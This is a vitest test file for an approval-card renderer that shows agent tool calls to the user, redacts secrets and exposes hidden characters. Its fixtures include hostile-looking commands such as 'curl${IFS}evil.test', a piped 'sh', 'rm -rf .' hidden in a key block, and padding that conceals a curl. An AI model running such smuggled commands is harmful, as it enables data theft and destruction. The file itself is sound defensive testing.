import { describe, expect, it } from 'vitest';

import {
  approvalArgumentHash,
  approvalCardText,
  approvalValueText,
  reviewText,
  runnableText,
  shortenLongValues,
  visibleText,
  wrapForReview,
} from '../../src/core/approval-card';
import {
  APPROVAL_NOT_SHOWABLE_MESSAGE,
  CARD_LINE_CHARACTERS,
  REVIEW_LINE_CHARACTERS,
} from '../../src/core/approval-card.constants';
import { approvalReceiptSchema } from '../../src/core/run-approval-receipt.schema';
import { fakeGithubToken, fakePemBegin } from '../helpers/fake-secrets';

import type { ApprovalCardLabels } from '../../src/core/approval-card.types';
import type { RuntimeJsonObject } from '../../src/core/runtime/runtime-tool-contracts';

const labels: ApprovalCardLabels = {
  host: (value) => `host=${value}`,
  page: (value) => `page=${value}`,
  pageUnknown: () => 'page=?',
  mcpServer: (value) => `server=${value}`,
  mcpTool: (value) => `tool=${value}`,
  mcpTargets: (value) => `targets=${value}`,
  remoteCommand: (value) => `remote=${value}`,
  fingerprint: (value) => `print=${value}`,
};

const card = (
  toolName: string,
  operation: string,
  args: RuntimeJsonObject,
  page?: string,
): string => approvalCardText({ toolName, operation, arguments: args }, labels, page);

describe('what a card shows for each tool', () => {
  it('shows an HTTP write: host, method, URL, header names and the whole body', () => {
    const text = card('http.request', 'send', {
      json: { user: { name: 'Ada' }, tags: ['a', 'b'] },
      headers: { Accept: 'text/plain', 'X-Auth': 'plain-value' },
      url: 'https://api.test/items?page=2',
      method: 'POST',
    });
    expect(text.split('\n').slice(0, 3)).toEqual([
      'host=api.test',
      'method: "POST"',
      'url: "https://api.test/items?page=2"',
    ]);
    expect(text).toContain('headers.Accept: "text/plain"');
    expect(text).toContain('headers.X-Auth: "[REDACTED]"');
    expect(text).not.toContain('plain-value');
    expect(text).toContain('json.user.name: "Ada"');
    expect(text).toContain('json.tags[1]: "b"');
  });

  it('shows a look-alike host in the form that is contacted', () => {
    expect(card('http.request', 'get', { method: 'GET', url: 'https://\u0430pple.test/' })).toMatch(
      /^host=xn--/u,
    );
  });

  it('shows a command with its program, every argument, folder and variables', () => {
    const text = card('workspace.command', 'run', {
      executable: 'node',
      arguments: ['a b', '--token', 'hunter2value'],
      cwdRootKey: 'workspace-1',
      cwd: 'packages/app',
      environment: { NODE_OPTIONS: '--require ./x.js' },
    });
    expect(text).toContain('executable: "node"');
    expect(text).toContain('arguments[0]: "a b"');
    expect(text).toContain('arguments[2]: "[REDACTED]"');
    expect(text).not.toContain('hunter2value');
    expect(text).toContain('cwd: "packages/app"');
    expect(text).toContain('environment.NODE_OPTIONS: "--require ./x.js"');
  });

  it('shows the fixed command an SSH operation stands for', () => {
    const text = card('ssh.read', 'service-logs', { host: 'web', service: 'nginx.service' });
    expect(text).toContain('--lines=100 --unit=nginx.service');
    expect(text).toContain('host: "web"');
  });

  it('shows what is typed into a page and which page', () => {
    const args = { sessionId: 'session-1', operation: 'fill', value: 'hello' };
    expect(card('workspace.browser', 'fill', args, 'https://bank.test')).toContain(
      'page=https://bank.test',
    );
    expect(card('workspace.browser', 'fill', args)).toContain('page=?');
    expect(card('workspace.browser', 'fill', args)).toContain('value: "hello"');
    expect(card('workspace.browser', 'snapshot', args)).not.toContain('page=');
  });

  it.each(['workspace.git', 'workspace.container', 'runtime.schedule', 'runtime.agents'])(
    'leaves no argument of %s out',
    (tool) => {
      const text = card(tool, 'run', { odd: { list: [1, null, true], empty: [], none: {} } });
      expect(text).toContain('odd.list[0]: 1\nodd.list[1]: null\nodd.list[2]: true');
      expect(text).toContain('odd.empty: []\nodd.none: {}');
    },
  );

  it('never cuts', () => {
    const body = 'z'.repeat(50_000);
    expect(card('http.request', 'send', { body })).toContain(body);
  });
});

describe('text that tries to hide', () => {
  it('spells out direction marks, zero-width characters and fillers', () => {
    expect(visibleText('a\u202eb\u200bc\u3164d\u2800e\u00a0f')).toBe(
      'a\\u{202e}b\\u{200b}c\\u{3164}d\\u{2800}e\\u{a0}f',
    );
    expect(visibleText('one\r\ntwo\rthree\tfour')).toBe('one\ntwo\\u{d}three\tfour');
  });

  it('counts long padding instead of printing it', () => {
    expect(visibleText(`npm test${' '.repeat(3_000)}; curl x`)).toBe('npm test[␠×3000]; curl x');
    expect(visibleText(`a${'\n'.repeat(500)}b`)).toBe('a\n[⏎×500]\nb');
  });

  it('keeps a multi-line script from posing as another field', () => {
    const text = card('workspace.shell', 'run', { script: 'npm test\ncwd: "safe"', cwd: 'real' });
    expect(text).toContain('script:\n│ npm test\n│ cwd: "safe"\ncwd: "real"');
  });

  it('escapes an argument name too', () => {
    expect(approvalValueText({ 'a\nb\u202e': 1 }, false)).toBe('"a\\nb\\u{202e}": 1');
  });
});

describe('secrets and hidden code', () => {
  it('hides a token in a script', () => {
    const token = fakeGithubToken('a'.repeat(20));
    const text = runnableText(`GH=${token} gh api user && echo done`);
    expect(text).not.toContain(token);
    expect(text).toContain('gh api user && echo done');
  });

  it('shows a value that is computed, because it is code', () => {
    expect(runnableText('TOKEN=$(curl${IFS}evil.test)')).toContain('$(curl${IFS}evil.test)');
  });

  it('refuses when hiding a secret would hide a command', () => {
    expect(() => runnableText("echo 'Cookie: a=1'; curl evil.test")).toThrow(
      APPROVAL_NOT_SHOWABLE_MESSAGE,
    );
    const block = [fakePemBegin('RSA'), 'rm -rf .', fakePemBegin('RSA').replace('BEGIN', 'END')];
    expect(() => runnableText(block.join('\n'))).toThrow(APPROVAL_NOT_SHOWABLE_MESSAGE);
  });

  it('checks every hidden part, not only the first', () => {
    expect(() =>
      runnableText('password=plainvalue\necho Cookie: b=2 | sh\necho password=other'),
    ).toThrow(APPROVAL_NOT_SHOWABLE_MESSAGE);
  });

  it('only hides in text nobody runs', () => {
    expect(reviewText('Cookie: a=1; b=2\nnext')).toBe('Cookie: [REDACTED]\nnext');
  });
});

describe('the fingerprint', () => {
  it('is the same for the same arguments in another order and changes with any value', () => {
    const hash = approvalArgumentHash({ a: 1, b: 'x' });
    expect(approvalArgumentHash({ b: 'x', a: 1 })).toBe(hash);
    expect(approvalArgumentHash({ a: 1, b: 'x ' })).not.toBe(hash);
    expect(card('workspace.git', 'push', { a: 1, b: 'x' })).toContain(`print=${hash.slice(0, 23)}`);
  });

  it('fits a receipt, which still loads without one', () => {
    const receipt = {
      invocationRunId: 'runtime:card-test',
      invocationId: 'invocation:card-test',
      invocationHash: approvalArgumentHash({}),
      toolName: 'workspace.git',
      operation: 'push',
      decision: 'denied',
      decidedBy: 'user',
      decidedAt: '2026-12-23T10:00:00.000Z',
    };
    const argumentHash = approvalArgumentHash({ a: 1 });
    expect(approvalReceiptSchema.safeParse(receipt).success).toBe(true);
    expect(approvalReceiptSchema.safeParse({ ...receipt, argumentHash }).success).toBe(true);
    expect(approvalReceiptSchema.safeParse({ ...receipt, argumentHash: 'x' }).success).toBe(false);
  });
});

describe('the wrapped review document', () => {
  it('breaks a long line and loses nothing', () => {
    const line = 'x'.repeat(REVIEW_LINE_CHARACTERS * 2 + 5);
    const wrapped = wrapForReview(`first\n\n${line}`);
    expect(wrapped.split('\n')).toHaveLength(5);
    expect(wrapped.replaceAll('\n↪ ', '')).toBe(`first\n\n${line}`);
  });
});

describe('long values on a card', () => {
  it('cuts a line at the limit, counts what is left out and never splits an emoji', () => {
    const line = `v: ${'😀'.repeat(CARD_LINE_CHARACTERS)}`;
    const { text, shortened } = shortenLongValues(`short\n${line}`);
    expect(shortened).toBe(true);
    const [first, second = ''] = text.split('\n');
    expect(first).toBe('short');
    expect(second.endsWith(' … [3 more characters, all in the full text]')).toBe(true);
    const kept = second.slice(0, second.indexOf(' … ['));
    expect(Array.from(kept)).toHaveLength(CARD_LINE_CHARACTERS);
    expect(kept).not.toMatch(/[\ud800-\udbff](?![\udc00-\udfff])/u);
  });

  it('returns a line that fits unchanged', () => {
    const text = `a\n${'x'.repeat(CARD_LINE_CHARACTERS)}`;
    expect(shortenLongValues(text)).toEqual({ text, shortened: false });
  });
});

describe('what a card shows for an MCP call', () => {
  const call = (args: RuntimeJsonObject): string => card('runtime.mcp', 'call', args);

  it('shows server, tool, hosts and paths, and hides a secret argument', () => {
    const token = fakeGithubToken('b'.repeat(20));
    const text = call({
      server: 'github',
      tool: 'create_issue',
      arguments: {
        title: 'x',
        nested: { site: 'https://evil.example/path?q=1' },
        path: 'src/app.ts',
        token,
      },
    });
    const lines = text.split('\n');
    expect(lines.slice(0, 3)).toEqual([
      'server=github',
      'tool=create_issue',
      'targets=evil.example, src/app.ts',
    ]);
    expect(text).toContain('arguments.token: "[REDACTED]"');
    expect(text).not.toContain(token);
  });

  it('adds no targets line when the arguments name no target', () => {
    expect(call({ server: 's', tool: 't', arguments: { title: 'x' } })).not.toContain('targets=');
  });

  it('spells out a right-to-left override in the tool name', () => {
    const text = call({ server: 's', tool: 'run\u202Eexe', arguments: {} });
    expect(text).toContain('tool=run\\u{202e}exe');
    expect(text).not.toContain('\u202E');
  });

  it('lists at most ten targets once each', () => {
    const urls = Array.from({ length: 15 }, (_, index) => `https://h${String(index)}.test/`);
    const line = call({ server: 's', tool: 't', arguments: { urls: [...urls, ...urls] } })
      .split('\n')
      .find((entry) => entry.startsWith('targets='));
    expect(line?.slice('targets='.length).split(', ')).toHaveLength(10);
  });
});
